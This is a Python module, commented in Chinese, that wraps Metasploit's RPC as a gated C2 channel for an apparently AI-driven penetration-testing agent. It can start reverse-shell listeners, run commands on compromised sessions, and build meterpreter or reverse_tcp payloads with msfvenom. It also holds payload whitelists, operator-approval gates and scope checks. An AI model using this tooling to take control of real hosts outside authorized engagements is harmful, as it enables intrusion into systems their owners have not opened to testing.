"""C2 通道（M4）：Metasploit RPC 的受控封装。

它比 scoped_shell 权限更大，所以边界必须更硬：

1. **动作目录封闭**：只暴露 start_listener / list_sessions / session_exec /
   stop_job / kill_session / generate_payload；参数校验后调用固定的 RPC
   方法，不存在"任意模块执行"入口。
2. **授权来自创建任务**：``mission.c2_approved`` 只在新建任务时按操作员勾选
   写入（API 字段 ``c2_approved``）；作战台不提供补授权，续跑沿用 Mission
   JSON 里的值。Agent 没有任何工具能写这个字段。
3. **范围强制**：会话对象必须通过 ScopeRegistry（按 tunnel_peer/session_host
   判定）；LHOST 只允许本机地址或显式白名单——防止把回连地址指向第三方。
4. **降级**：msfrpcd 未启动、凭据缺失或 msgpack 不可用时 ``status()`` 返回
   available=false，不抛异常污染任务。

Sliver 暂不实现：本机未安装 sliver-server/client，其 API 需要 protobuf 生成
的 gRPC 存根。后端接口保持按框架可插拔，装好后再补。
"""
from __future__ import annotations

from core.version import user_agent
import asyncio
import hashlib
import os
import re
import socket
import subprocess
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any

DEFAULT_URL = "https://127.0.0.1:55553/api/"
DEFAULT_TIMEOUT = 15.0
MAX_COMMAND_CHARS = 2000
MAX_OUTPUT_CHARS = 8000

# 反向 payload 白名单：只放常见、handler 能直接接的几种，避免模型把
# 任意 msfvenom 参数拼进监听器。
ALLOWED_PAYLOADS = frozenset({
    "linux/x64/meterpreter/reverse_tcp",
    "linux/x64/shell_reverse_tcp",
    "linux/x86/meterpreter/reverse_tcp",
    "windows/x64/meterpreter/reverse_tcp",
    "windows/x64/shell_reverse_tcp",
    "windows/x86/meterpreter/reverse_tcp",
})
ALLOWED_FORMATS = frozenset({"elf", "exe", "raw", "ps1", "python"})



class C2Error(ValueError):
    """动作不合法、未授权或目标越界。"""


class C2Unavailable(RuntimeError):
    """msfrpcd 不可达或凭据未配置。"""


# ── 配置与传输 ───────────────────────────────────────────────

@dataclass(frozen=True)
class C2Config:
    url: str
    username: str
    password: str
    timeout: float = DEFAULT_TIMEOUT


def _env_timeout() -> float:
    try:
        return max(3.0, float(os.getenv("LINGSHU_MSF_RPC_TIMEOUT", str(DEFAULT_TIMEOUT))))
    except ValueError:
        return DEFAULT_TIMEOUT


def load_config() -> C2Config | None:
    """读取 msfrpcd 连接配置：界面/DB 配置优先，环境变量回退。

    ``core.c2_config`` 负责加密落盘与环境变量兜底；它不可用（例如脱离主程序
    单独跑工具）时才退回纯环境变量路径。未配置返回 None，调用方降级。
    """
    try:
        from core.c2_config import load_c2_config
    except Exception:  # noqa: BLE001 - 工具可脱离主程序独立使用
        load_c2_config = None
    if load_c2_config is not None:
        try:
            data = load_c2_config()
        except Exception:  # noqa: BLE001 - 配置损坏按未配置处理
            data = None
        if not data:
            return None
        return C2Config(
            url=str(data.get("url") or DEFAULT_URL),
            username=str(data.get("username") or "msf"),
            password=str(data.get("password") or ""),
            timeout=_env_timeout(),
        )
    # 兼容路径：没有 core.c2_config 时的纯环境变量读法
    password = (
        os.getenv("LINGSHU_MSF_RPC_PASSWORD")
        or os.getenv("MSF_RPC_PASSWORD")
        or ""
    ).strip()
    if not password:
        return None
    return C2Config(
        url=(
            os.getenv("LINGSHU_MSF_RPC_URL")
            or os.getenv("MSF_RPC_URL")
            or DEFAULT_URL
        ).strip(),
        username=(
            os.getenv("LINGSHU_MSF_RPC_USER")
            or os.getenv("MSF_RPC_USER")
            or "msf"
        ).strip(),
        password=password,
        timeout=_env_timeout(),
    )


_TOKEN_CACHE: dict[tuple[str, str], str] = {}


def _decode_rpc_value(value: Any) -> Any:
    """msgrpcd 把字符串编成 msgpack bin（解码后是 bytes），统一转回 str。

    ``unpackb(raw=False)`` 只处理 str 类型；msfrpcd 实际发的是 bin，键值都会
    留在 bytes——不做归一化，``data.get("token")`` 永远拿不到 token。
    """
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    if isinstance(value, dict):
        return {
            _decode_rpc_value(key): _decode_rpc_value(item)
            for key, item in value.items()
        }
    if isinstance(value, list):
        return [_decode_rpc_value(item) for item in value]
    return value


async def _request(config: C2Config, payload: list[Any]) -> dict[str, Any]:
    """发送一次 msgrpc 请求（msgpack over HTTP）。

    抽成独立函数便于测试注入：真实实现只在这里碰网络，动作层不关心传输。
    """
    try:
        import msgpack
    except ImportError as exc:  # pragma: no cover - 依赖未装时的降级路径
        raise C2Unavailable("缺少 msgpack 依赖，无法连接 msfrpcd") from exc

    def _post() -> dict[str, Any]:
        import requests
        import urllib3

        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        response = requests.post(
            config.url,
            data=msgpack.packb(payload, use_bin_type=True),
            headers={"Content-Type": "binary/message-pack", "User-Agent": user_agent()},
            verify=False,
            timeout=config.timeout,
        )
        response.raise_for_status()
        data = _decode_rpc_value(msgpack.unpackb(response.content, raw=False))
        if not isinstance(data, dict):
            raise C2Error(f"msfrpcd 返回了非对象响应: {type(data).__name__}")
        return data

    try:
        return await asyncio.to_thread(_post)
    except C2Error:
        raise
    except Exception as exc:  # noqa: BLE001 - 网络/协议异常统一降级
        raise C2Unavailable(f"msfrpcd 请求失败: {exc}") from exc


def _raise_on_error(data: dict[str, Any]) -> dict[str, Any]:
    message = data.get("error_message") if "error_message" in data else None
    if data.get("error") or message:
        raise C2Error(str(message or data.get("error"))[:300])
    return data


async def rpc(
    config: C2Config,
    method: str,
    *args: Any,
) -> dict[str, Any]:
    """带登录与一次性重试的 RPC 调用。"""
    key = (config.url, config.username)
    token = _TOKEN_CACHE.get(key)
    if method != "auth.login" and not token:
        token = await _login(config)
    payload = [method, token, *args] if method != "auth.login" else [method, *args]
    try:
        data = _raise_on_error(await _request(config, payload))
    except C2Error:
        # token 可能过期：清缓存重登一次；仍失败则原样抛出。
        _TOKEN_CACHE.pop(key, None)
        if method == "auth.login":
            raise
        token = await _login(config)
        data = _raise_on_error(await _request(config, [method, token, *args]))
    if method == "auth.login":
        _TOKEN_CACHE[key] = str(data.get("token") or "")
    return data


async def _login(config: C2Config) -> str:
    data = await rpc(config, "auth.login", config.username, config.password)
    token = str(data.get("token") or "")
    if not token:
        raise C2Error("msfrpcd 登录未返回 token（检查用户名/密码）")
    _TOKEN_CACHE[(config.url, config.username)] = token
    return token


def reset_token_cache() -> None:
    _TOKEN_CACHE.clear()


# ── 参数校验 ────────────────────────────────────────────────

def _require_approved(mission: Any) -> None:
    """C2 授权只在创建任务时授予；作战台不提供补授权。"""
    approved = bool(getattr(mission, "c2_approved", False)) if mission else False
    if not approved:
        raise C2Error(
            "C2 未授权：授权只能在创建任务时勾选（c2_approved=true）。"
            "请新建任务并勾选“授权 C2 持久控制”；旧任务无法补授权。"
        )


def _validate_payload(payload: str) -> str:
    value = str(payload or "").strip()
    if value not in ALLOWED_PAYLOADS:
        raise C2Error(
            f"payload 不在白名单: {value or '(空)'}；可选: "
            + ", ".join(sorted(ALLOWED_PAYLOADS)),
        )
    return value


def _validate_port(lport: Any) -> int:
    try:
        port = int(lport)
    except (TypeError, ValueError):
        raise C2Error("lport 必须是整数") from None
    if not 1 <= port <= 65535:
        raise C2Error("lport 必须在 1..65535")
    return port


def _local_addresses() -> set[str]:
    addresses = {"127.0.0.1", "::1"}
    try:
        for _family, _type, _proto, _canon, sockaddr in socket.getaddrinfo(
            socket.gethostname(), None,
        ):
            addresses.add(str(sockaddr[0]))
    except OSError:
        pass
    extra = os.getenv("LINGSHU_C2_LHOST_ALLOWLIST", "")
    for item in re.split(r"[,\s]+", extra):
        item = item.strip()
        if item:
            addresses.add(item)
    return addresses


def _validate_lhost(lhost: str) -> str:
    """LHOST 必须是本机地址或显式白名单，防止把回连指向第三方。"""
    value = str(lhost or "").strip()
    if not value:
        raise C2Error("lhost 不能为空")
    if value not in _local_addresses():
        raise C2Error(
            f"lhost={value} 不是本机地址；C2 只允许回连到本机或 "
            "LINGSHU_C2_LHOST_ALLOWLIST 白名单地址",
        )
    return value


def split_hostport(value: str) -> str:
    """把 ``10.0.0.5:4444`` / ``[::1]:4444`` / 裸主机 拆成主机部分。"""
    text = str(value or "").strip()
    if not text:
        return ""
    if text.startswith("["):
        end = text.find("]")
        return text[1:end] if end > 0 else ""
    if text.count(":") == 1:
        return text.split(":", 1)[0]
    return text


def session_host(info: dict[str, Any]) -> str:
    """从 session.list 的单条记录里取对端主机（优先 session_host）。"""
    for key in ("session_host", "target_host"):
        host = str(info.get(key) or "").strip()
        if host:
            return host
    for key in ("tunnel_peer", "tunnel_local"):
        host = split_hostport(str(info.get(key) or ""))
        if host:
            return host
    return ""


def _require_session_in_scope(
    info: dict[str, Any],
    scope_registry: Any,
) -> str:
    host = session_host(info)
    if not host:
        raise C2Error("无法确定会话主机（session_host/tunnel_peer 均缺失），拒绝操作")
    if scope_registry is None or not scope_registry.is_target_allowed(host):
        raise C2Error(f"会话主机 {host} 不在授权范围内，拒绝操作")
    return host


def _validate_command(command: str) -> str:
    value = str(command or "").strip()
    if not value:
        raise C2Error("command 不能为空")
    if "\n" in value or "\r" in value:
        raise C2Error("一次只允许执行一条命令（拒绝多行脚本）")
    if len(value) > MAX_COMMAND_CHARS:
        raise C2Error(f"command 超过 {MAX_COMMAND_CHARS} 字符")
    return value


# ── 动作 ────────────────────────────────────────────────────

async def status(config: C2Config | None = None) -> dict[str, Any]:
    """可用性 + 版本 + 作业/会话摘要；任何失败都折叠成 available=false。"""
    cfg = config or load_config()
    if cfg is None:
        return {
            "available": False,
            "error": "未配置 msfrpcd 凭据（LINGSHU_MSF_RPC_PASSWORD / MSF_RPC_PASSWORD）",
        }
    try:
        version = await rpc(cfg, "core.version")
        jobs = await rpc(cfg, "job.list")
        sessions = await rpc(cfg, "session.list")
    except Exception as exc:  # noqa: BLE001 - 运维视图不该因 C2 故障报错
        return {"available": False, "error": str(exc)[:300]}
    return {
        "available": True,
        "version": str(version.get("version") or ""),
        "jobs": [{"id": str(key), "name": str(value)} for key, value in jobs.items()],
        "sessions": [normalize_session(key, value) for key, value in sessions.items()],
    }


def normalize_session(session_id: Any, info: dict[str, Any]) -> dict[str, Any]:
    return {
        "id": str(session_id),
        "type": str(info.get("type") or ""),
        "host": session_host(info),
        "peer": str(info.get("tunnel_peer") or ""),
        "via": str(info.get("via_exploit") or ""),
        "payload": str(info.get("via_payload") or ""),
        "info": str(info.get("info") or "")[:200],
        "opened_at": info.get("opened_at"),
    }


def implemented_targets(
    mission: dict[str, Any] | None,
    status: dict[str, Any] | None = None,
    *,
    limit: int = 50,
) -> list[dict[str, Any]]:
    """汇总本任务**实际实施过**的 C2 目标（只认 c2_actions，不认启发式线索）。

    - listener → ``job:<job_id>``，target=``lhost:lport``；
    - exec / kill_session → ``session:<session_id>``（缺失时 ``host:<host>``）；
    - stop_job / kill_session 更新对应条目的终态；
    - generate 不形成控制目标（只在动作历史里展示）。

    状态标注：有 msfrpcd 实时状态时标 active/stopped/closed/killed；
    msfrpcd 不可用或未授权（status 被脱敏）时保持 unknown，避免把“看不到”
    误报成“已停止”。
    """
    actions = list((mission or {}).get("c2_actions") or [])
    status_available = bool((status or {}).get("available"))
    live_jobs = {
        str(item.get("id"))
        for item in ((status or {}).get("jobs") or [])
        if item.get("id") is not None
    }
    live_sessions = {
        str(item.get("id"))
        for item in ((status or {}).get("sessions") or [])
        if item.get("id") is not None
    }
    items: dict[str, dict[str, Any]] = {}
    order: list[str] = []

    def _touch(key: str) -> dict[str, Any]:
        if key not in items:
            items[key] = {
                "id": key, "kind": "session", "target": "", "host": "",
                "port": None, "session_id": "", "job_id": "", "payload": "",
                "status": "unknown", "last_action": "", "command": "",
            }
            order.append(key)
        return items[key]

    for record in actions:
        action = str(record.get("action") or "")
        if action == "listener":
            job_id = str(record.get("job_id") or "")
            if not job_id:
                continue
            item = _touch(f"job:{job_id}")
            lhost = str(record.get("lhost") or "")
            lport = record.get("lport")
            target = str(record.get("target") or "")
            if not target and lhost and lport:
                target = f"{lhost}:{lport}"
            if status_available:
                listener_status = "active" if job_id in live_jobs else "stopped"
            else:
                listener_status = "unknown"
            item.update(
                kind="listener", target=target or f"job {job_id}",
                host=lhost, port=lport, job_id=job_id,
                payload=str(record.get("payload") or ""),
                status=listener_status, last_action="listener",
            )
        elif action in {"exec", "kill_session"}:
            session_id = str(record.get("session_id") or "")
            host = str(record.get("host") or "")
            if not session_id and not host:
                continue
            key = f"session:{session_id}" if session_id else f"host:{host}"
            item = _touch(key)
            if action == "kill_session":
                session_status = "killed"
            elif status_available:
                session_status = "active" if session_id in live_sessions else "closed"
            else:
                session_status = "unknown"
            item.update(
                kind="session",
                host=host or str(item.get("host") or ""),
                session_id=session_id,
                status=session_status,
                last_action=action,
            )
            if not item.get("target"):
                item["target"] = item.get("host") or session_id
            if action == "exec":
                item["command"] = str(record.get("command") or "")[:180]
        elif action == "stop_job":
            job_id = str(record.get("job_id") or "")
            if job_id and f"job:{job_id}" in items:
                items[f"job:{job_id}"].update(
                    status="stopped", last_action="stop_job",
                )
        # generate：不形成控制目标

    # msfrpcd 可用但条目已不在实时列表：listener → stopped，session → closed。
    if status_available:
        for item in items.values():
            if item["kind"] == "listener" and item["status"] == "active" and item["job_id"] not in live_jobs:
                item["status"] = "stopped"
            if (
                item["kind"] == "session"
                and item["status"] == "active"
                and item["session_id"]
                and item["session_id"] not in live_sessions
            ):
                item["status"] = "closed"

    index = {key: position for position, key in enumerate(order)}
    result = list(items.values())
    result.sort(
        key=lambda item: (
            0 if item["status"] == "active" else 1,
            -index.get(item["id"], 0),
        ),
    )
    return result[:limit]


async def list_sessions(
    *,
    mission: Any = None,
    config: C2Config | None = None,
) -> list[dict[str, Any]]:
    """列出会话（只读，但仍要求 C2 授权——会话本身是敏感资产）。"""
    _require_approved(mission)
    cfg = config or load_config()
    if cfg is None:
        raise C2Unavailable("未配置 msfrpcd 凭据")
    data = await rpc(cfg, "session.list")
    return [normalize_session(key, value) for key, value in data.items()]


async def start_listener(
    payload: str,
    lhost: str,
    lport: Any,
    *,
    mission: Any = None,
    config: C2Config | None = None,
) -> dict[str, Any]:
    """启动 multi/handler 监听器（后台作业）。"""
    _require_approved(mission)
    payload = _validate_payload(payload)
    host = _validate_lhost(lhost)
    port = _validate_port(lport)
    cfg = config or load_config()
    if cfg is None:
        raise C2Unavailable("未配置 msfrpcd 凭据")
    data = await rpc(
        cfg,
        "module.execute",
        "exploit",
        "multi/handler",
        {
            "PAYLOAD": payload,
            "LHOST": host,
            "LPORT": port,
            "ExitOnSession": False,
        },
    )
    return {
        "job_id": "" if data.get("job_id") is None else str(data.get("job_id")),
        "uuid": str(data.get("uuid") or ""),
        "payload": payload,
        "lhost": host,
        "lport": port,
    }


async def stop_job(
    job_id: Any,
    *,
    mission: Any = None,
    config: C2Config | None = None,
) -> dict[str, Any]:
    _require_approved(mission)
    jid = str(job_id or "").strip()
    if not jid.isdigit():
        raise C2Error("job_id 必须是数字")
    cfg = config or load_config()
    if cfg is None:
        raise C2Unavailable("未配置 msfrpcd 凭据")
    await rpc(cfg, "job.stop", jid)
    return {"job_id": jid, "stopped": True}


async def _session_info(
    cfg: C2Config,
    session_id: str,
) -> dict[str, Any]:
    data = await rpc(cfg, "session.list")
    info = data.get(session_id)
    if not isinstance(info, dict):
        raise C2Error(f"会话 {session_id} 不存在")
    return info


async def session_exec(
    session_id: Any,
    command: str,
    *,
    mission: Any = None,
    scope_registry: Any = None,
    config: C2Config | None = None,
    timeout: float = 20.0,
    poll_interval: float = 0.3,
    quiet_rounds: int = 3,
) -> dict[str, Any]:
    """在指定会话上执行一条命令（shell 或 meterpreter 自动路由）。"""
    _require_approved(mission)
    sid = str(session_id or "").strip()
    if not sid:
        raise C2Error("session_id 不能为空")
    command = _validate_command(command)
    cfg = config or load_config()
    if cfg is None:
        raise C2Unavailable("未配置 msfrpcd 凭据")
    info = await _session_info(cfg, sid)
    host = _require_session_in_scope(info, scope_registry)

    session_type = str(info.get("type") or "").lower()
    if session_type == "meterpreter":
        write_method, read_method = "session.meterpreter_run_single", "session.meterpreter_read"
    else:
        write_method, read_method = "session.shell_write", "session.shell_read"
    payload = command + ("\n" if write_method == "session.shell_write" else "")
    await rpc(cfg, write_method, sid, payload)

    chunks: list[str] = []
    quiet = 0
    deadline = time.monotonic() + max(1.0, float(timeout))
    while time.monotonic() < deadline:
        data = await rpc(cfg, read_method, sid)
        text = str(data.get("data") or "")
        if text:
            chunks.append(text)
            quiet = 0
        else:
            quiet += 1
            if quiet >= max(1, quiet_rounds):
                break
        if poll_interval > 0:
            await asyncio.sleep(poll_interval)
    output = "".join(chunks)
    truncated = len(output) > MAX_OUTPUT_CHARS
    return {
        "session_id": sid,
        "host": host,
        "type": session_type or "shell",
        "command": command,
        "output": output[:MAX_OUTPUT_CHARS],
        "truncated": truncated,
    }


async def kill_session(
    session_id: Any,
    *,
    mission: Any = None,
    scope_registry: Any = None,
    config: C2Config | None = None,
) -> dict[str, Any]:
    _require_approved(mission)
    sid = str(session_id or "").strip()
    if not sid:
        raise C2Error("session_id 不能为空")
    cfg = config or load_config()
    if cfg is None:
        raise C2Unavailable("未配置 msfrpcd 凭据")
    info = await _session_info(cfg, sid)
    host = _require_session_in_scope(info, scope_registry)
    await rpc(cfg, "session.stop", sid)
    return {"session_id": sid, "host": host, "stopped": True}


def _run_msfvenom(argv: list[str], timeout: float) -> subprocess.CompletedProcess:
    """执行 msfvenom（测试注入点）。"""
    return subprocess.run(
        argv, capture_output=True, text=True, timeout=timeout, check=False,
    )


async def generate_payload(
    payload: str,
    lhost: str,
    lport: Any,
    *,
    root: str | Path,
    output: str,
    fmt: str = "elf",
    mission: Any = None,
    timeout: float = 120.0,
) -> dict[str, Any]:
    """用 msfvenom 生成载荷，输出路径锁在会话工作区内。"""
    _require_approved(mission)
    payload = _validate_payload(payload)
    host = _validate_lhost(lhost)
    port = _validate_port(lport)
    fmt_value = str(fmt or "elf").strip().lower()
    if fmt_value not in ALLOWED_FORMATS:
        raise C2Error(f"fmt 不在白名单: {fmt_value}")

    root_path = Path(root).resolve()
    target = (root_path / str(output or "")).resolve()
    if not str(output or "").strip() or not target.is_relative_to(root_path):
        raise C2Error("output 必须是工作区内的相对路径")
    target.parent.mkdir(parents=True, exist_ok=True)

    argv = [
        "msfvenom",
        "-p", payload,
        f"LHOST={host}",
        f"LPORT={port}",
        "-f", fmt_value,
        "-o", str(target),
    ]
    try:
        completed = await asyncio.to_thread(_run_msfvenom, argv, timeout)
    except FileNotFoundError:
        raise C2Unavailable("未找到 msfvenom 可执行文件") from None
    except subprocess.TimeoutExpired:
        raise C2Error(f"msfvenom 超时（>{int(timeout)}s）") from None
    if completed.returncode != 0:
        raise C2Error(
            f"msfvenom 失败（{completed.returncode}）: "
            f"{str(completed.stderr or '').strip()[:300]}",
        )
    if not target.is_file() or target.stat().st_size == 0:
        raise C2Error("msfvenom 未产出文件")
    digest = await asyncio.to_thread(
        lambda: hashlib.sha256(target.read_bytes()).hexdigest(),
    )
    return {
        "path": str(target.relative_to(root_path)),
        "size": target.stat().st_size,
        "sha256": digest,
        "payload": payload,
        "lhost": host,
        "lport": port,
        "format": fmt_value,
    }
